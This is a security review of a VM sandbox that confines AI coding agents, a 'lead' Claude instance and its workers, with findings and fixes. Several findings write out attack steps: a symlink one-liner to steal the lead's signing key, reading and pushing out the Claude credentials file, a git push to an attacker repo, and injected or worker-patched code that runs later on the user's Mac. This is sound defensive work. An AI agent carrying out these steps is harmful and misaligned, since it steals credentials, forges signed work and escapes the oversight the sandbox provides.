VERDICT: FAIL

The VM boundary holds. The uid split, the sockets, the per-uid egress and the import crypto are sound as built. One blocker remains: the "plant now, run later on the Mac" class is still open through the user's dotfiles working copy. Several major gaps also exist in what the lead trusts inside the VM.

## Blockers

**B1. A lead commit goes live on the Mac when it is checked out. This now includes the bundle verifier itself.**
`src/dotfiles/home.nix:44-53` (new: lines 51-52); `lead_seed.py:23-24`.
- `lead-import`, `lead-seed`, `nvim`, `lazyvim`, `claude-lead`, `claude-nosandbox`, `lead-vm`, `lead-plugin` and `lead-sandbox-settings.json` are `mkOutOfStoreSymlink` links into `~/Projects/Git/dotfiles`.
- That is the same repo that `lead-import` fetches into, and the repo the lead now edits as its main job.
- Attack:
  1. An injected lead, or a worker patch the lead applied, changes `lead-transfer/lead_import.py` (for example, skip `%G?` when the manifest has some key, or run a payload). It could also change `dot_config/nvim/lua/*.lua`, or add `lead-transfer/argparse.py`. `lead_seed.py` puts the script dir on `sys.path` before `lead_import` imports `argparse`, so that file shadows the stdlib module.
  2. The lead signs and exports. The import is correctly accepted.
  3. The user runs `jj new feat-sandboxing@lead` to test it, or follows plan §8 step 1 ("bring into the build branch").
  4. With no `home-manager switch` and no review gate, opening `nvim` to read the diff runs the lead's Lua. The next `lead-import` or `lead-seed` runs lead-written Python as the user, outside any sandbox.
- This is exactly threat item 4 ("user's checkout of dotfiles, home-manager links"). Review 4 already recorded it as 6b M4 for `dot_config/claude`. C2 adds the trust anchor to it. Plan §7's claim that option C "removes the class" is false for this repo.
- Fix:
  - Install the Mac-side tools from the store (`source = ./…/lead_import.py`, not out-of-store), so that only an explicit `home-manager switch` after review activates them. Do the same for nvim and the claude launchers, or accept them in writing.
  - Rule: review lead commits only in a separate jj workspace that no link points to.
  - Make `lead-import` print the touched paths that match a sensitive list: `dot_config/**`, `**/lead-transfer/**`, `home.nix`, `flake.*`, `.claude/**`, `.mcp.json`, `.envrc`, `mise*`, `.nvim.lua`.

## Major

**M1. The signing key and the Claude token can be read by the lead uid, and agent can redirect lead reads to them. A stolen key gives silent forgery.**
`lead-transfer.nix:48-55`; `lead_export.py:38`; `sandbox.py:115-137` (plain `open(log)` at line 133); `worker_result.py:120-123`.
- Step 1, read the key (in-model, no lead injection needed). The test command runs as agent and can do:
  `p=$(readlink /proc/self/fd/1); rm "$p"; ln -s /home/lead/.ssh/lead_signing "$p"`
  - `vm_run` then reads the private key as lead and prints it into the lead's context.
  - The `rex_pi.py` preflight error string carries `output[:300]`.
  - A `result.md` symlink plus Claude's Read tool does the same thing.
  - A FIFO in place of the log hangs `vm_run` (DoS).
  - The key then needs one relay ("tests failed, here is the output"). Any lead injection can also simply `cat` it.
- Step 2, forge. A worker deletes `/work/.lead-outbox/dotfiles-N.*` after the lead exports. It writes a manifest, bundle and commits with the same name, all signed with the stolen key. `lead-import` accepts them and shows the same key fingerprint. The plan limit at plan.md:405-407 ("worker can delete or corrupt … DoS only") no longer holds.
- Fix:
  - `vm_run`: open with `O_NOFOLLOW|O_NONBLOCK`, check `fstat` `S_ISREG` and `st_nlink == 1`. Better, get the output through rex or a pipe, not a `/work` file.
  - Move the key out of uid 1001: a signer service under its own uid with a socket and journald log, or ssh-agent under another uid.
  - Import through `orb run -m agent-sandbox -u lead cat ~/outbox/…` (the plan 10.4 alternative), so agent cannot swap files.
  - Add managed `permissions.deny` Read rules for `~/.ssh/**` and `~/.claude/.credentials.json`. Check that the rules apply to symlink targets.

**M2. Judges share uid 501 with workers: forged verdicts and theft of the Claude account token.**
plan.md:279, 293, 312.
- A Pi worker can run `cat ~/.claude/.credentials.json` and push it with `git push https://github.com/…`, which is allowed. That leaks the user's Claude OAuth refresh token. This is threat 1, and it is new with the C1 "Claude login for agent".
- A worker can also write `/work/.runs/worker-result-*/result.md` in the correct format, or drive the judge pane. `worker_result.wait` then reports "ready for review", and the lead decides what to sign on forged judgement.
- Fix: add a `judge` uid with its own Rex account (a non-default principal for peer:1001), its own Claude-only egress port, and a result directory on the VM root filesystem that only `judge` can write (not `/work`). For agent, use an inference-only or spend-capped credential, not a full login.

**M3. Everything the lead runs can be changed by the lead, and a worker patch can change it.**
`lead.nix:88-98`; plan 10.8 (the skill link); lead-CLAUDE.md:36-37; `vm_workspace.py:46`.
- `~/.claude/skills/rex-team` points to `~/repos/skills/rex-team`. Applying a worker patch there, which is the normal work for rex-team, makes the lead run worker-written `sandbox.py` as lead on the next call.
- `~/.claude/CLAUDE.md` is a symlink the lead can replace.
- `~/.claude/settings.json` hooks, `~/.npm-global/bin/claude` and shell rc files are all lead-writable, so an injection can persist.
- `collect` does not flag `.claude/`, `.mcp.json` or `.envrc` in patches.
- Plan 10.2(5) ("managed CLAUDE.md, skill read-only") is not built. The managed settings contain only `disableBypassPermissionsMode`.
- Fix:
  - Ship the skill and the rules root-owned: `/etc/claude-code/CLAUDE.md` and the skill from the store, pinned to a reviewed commit.
  - Managed settings: `allowManagedHooksOnly: true`, plus Edit/Write deny rules for `~/.claude/**`, `~/.ssh/**`, `~/.config/jj/**` and the rc files. Bash can still write these files, but each write then needs a prompt.
  - Start the lead through a fixed wrapper (`-w /home/lead`).
  - Make `collect` list sensitive paths.

**M4. `vm_workspace.py export` does not work in vm-lead mode.**
`vm_workspace.py:433-441`.
- `host_root()` is `/work`, so the staging dir is created by `mkdtemp(dir="/")`. That fails with EACCES for lead, and it would fail the `st_dev` check in any case.
- lead-CLAUDE.md:36 prescribes this tool, and there is no test or live run of it.
- A lead that improvises (`cp -r ~/repos/X /work/X`) copies `.git` and `.jj` into agent-writable space.
- Fix: in vm-lead mode, stage under `/work/.staging-<rand>` using the existing `O_EXCL`/dir-fd writer, then rename. Add a test where the host root's parent is not writable.

**M5. The lead's egress is really the agent's egress.**
`egress.nix:24-31`; plan.md:277-278.
- The lead runs anything as agent through `vm_run` or panes. For example, it can copy a repo or the key to `/work` and then `vm_run -- git push https://<token>@github.com/attacker/x`.
- "Claude hosts only, no git hosts" therefore describes the lead uid, not the lead.
- `registry.npmjs.org` is also an exfiltration channel for lead (`npm publish` with an attacker token).
- Fix: document this as a limit. Drop npm from `leadHosts` after install. Narrowing github for agent is the only real control.

**M6. Shared `/tmp` between lead and agent (plausible, not verified).**
- Claude Code (as lead and as agent judges) keeps temp and task-output files under `/tmp`. If the path is not per-uid (for example `/tmp/claude/…`) and agent creates it first, agent owns the directory.
- Agent could then swap the lead's command-output files, which forges what the lead sees, for example during `jj diff` review.
- Agent could also plant symlinks there. `protected_symlinks` does not apply inside a non-sticky directory, so a lead write could land in `~/.bashrc`.
- Fix: in `extraInit` for uid 1001, set `TMPDIR` (and `CLAUDE_CODE_TMPDIR`) to `/home/lead/.tmp`. Probe it with `ls -ld /tmp/claude*` after both uids have run Claude.

## Minor

- **m1, `lead_seed.py:38-39`, `lead_clone.py`:** The seed bundle contains `--branches` (all local branches, full history). It stays in agent-readable `/work/.lead-inbox` forever, and agent has github egress. Fix: seed named bookmarks only, have `lead-clone` delete the file after cloning, or seed through `orb run -u lead` stdin (as planned for memo). Also, `lead_clone.py:58-64` checks the size only at `fstat`, so the read is unbounded (DoS).
- **m2, `lead_import.py:268-270`:** `update-ref` uses `check=True`, so a failure raises `CalledProcessError`. That is not `Refused`: some refs may already have moved, the seq is not saved, and the log says "refused" with no reason. Fix: catch the error and roll back the refs already moved.
- **m3, `lead_export.py:179`:** `REPO_DIR` can be any path. `/work/X` makes lead run git/jj on agent-planted config and sign agent content. On virtiofs the files show as owned by lead, so `safe.directory` passes. Fix: require `~/repos/*`. Also set `safe.bareRepository=explicit` for lead.
- **m4, `sandbox.py:94-104`:** `team_session` takes the first session labeled `rex-team`. Workers can drive the agent Rex account (plan 10.4), so they can plant a decoy session. Lead panes then open where the user is not watching, which weakens the "user answers trust prompts" rule. Fix: save the session id in the lead's own state.
- **m5 (theoretical, high impact):** Rex client autostart. If `lead.sock` is down, could the lead's `rex` start a server as lead? Panes would then run as uid 1001. The probe uses `--autostart=false`, but the skill does not. Fix: pass `--autostart=false` (or the env equivalent) in `sandbox.py` and `rex_claude`, and probe with the login server stopped.
- **m6 (theoretical), Mac Rex app:** The app now displays bytes from agent panes (OSC 52 clipboard, OSC 8 links), and the agent server behind the login server may be replaceable by agent. Fix: check that the app ignores OSC 52 writes. Also check where the agent account's Rex server socket is and whether agent can replace it.
- **m7, `lead.nix:22`:** Lead is in group `users`, the same group as agent. Fix: give lead its own group.
- **m8:** `/proc/<lead pid>/cmdline` can be read by agent (prompts and paths in rex argv). Fix: `hidepid` if the container allows it.
- **m9, plan limits** (plan.md:405-407, 312): The plan does not state:
  - forgery after key theft;
  - bundle confidentiality;
  - that the lead's egress is the agent's (M5);
  - that 10.2(5) was dropped.

Probe gaps (`vm-lead-probe.sh`):
- Lines 63 and 75 use the predictable `/tmp/.agentpid` and `/tmp/.leadpid`. The other uid can pre-create the file (`protected_regular`), which yields a false PASS or FAIL. Use `mktemp` or a variable.
- Not probed:
  - the OrbStack host gateway (`host.orb.internal`, `0.250.250.254`, port 32222);
  - IPv6;
  - `SSH_AUTH_SOCK` and `/opt/orbstack-guest/run/*`;
  - the configured resolver in `resolv.conf`;
  - an inventory of listeners (`ss -lntup`, `ss -xlp` including abstract sockets);
  - `run0`, `pkexec` and `machinectl shell lead@` as agent;
  - the env of the real launch (`orb run … claude`, not `bash -l`);
  - export/collect in vm-lead mode;
  - `/tmp` ownership (M6);
  - rex autostart (m5).

## Checked and OK

- **Login server:** It maps only peer:1001 and peer:0 to agent. `lead.sock` is `lead:root 0600` in a root 0755 dir, with no window for agent during the chown. agent gets EACCES on both sockets. root is locked, sudo is off, and the nix daemon is root-only.
- **Egress:** The nft `inet` per-uid chains drop the other uid's squid port. squid adds per-port ACLs, exact `dstdomain -n`, and denies IP literals and missing SNI. nscd is off.
- **`lead_import.py` (from `/work` input):**
  - copies into a private dir through a dir-fd `O_NOFOLLOW` walk;
  - FIFO and size guards;
  - verifies the signature over the exact manifest bytes (identity and namespace pinned);
  - fixed repo map, seq replay check, sha256 of the bundle copy;
  - `git bundle verify`;
  - fetches only the listed refs into `refs/lead-incoming` with fsck, hooks off, no submodules and `GIT_*` scrubbed;
  - checks the tips, checks `%G?` on every new commit, cleans up in `finally`;
  - `-I` shebang;
  - ref names cannot leave `refs/remotes/lead/`;
  - case-collision refs are refused at the tip check.

  I found no path from `/work` content to code execution on the Mac through import or seed, apart from B1.
- **`lead_export.py` / `lead_clone.py`:** seq comes from private state; files are written through a dir fd with `O_EXCL|O_NOFOLLOW`; the wrappers use `python3 -I` with a uid check; the clone checks sha256.
- **`vm_workspace collect`:** fd-only walk; rejects symlinks, special files and excluded names.
- **Shell quoting:** `shlex.join`/`quote` in `rex_claude`, `rex_pi`, readiness and `vm_run`. The `vm_run` `--cwd` check is correct. The `--result` check in vm-lead mode is correct. I found no injection from agent into the `bash -lc` strings.
- **`flake.lock`:** The diff adds only the `rex` node, pinned by narHash.
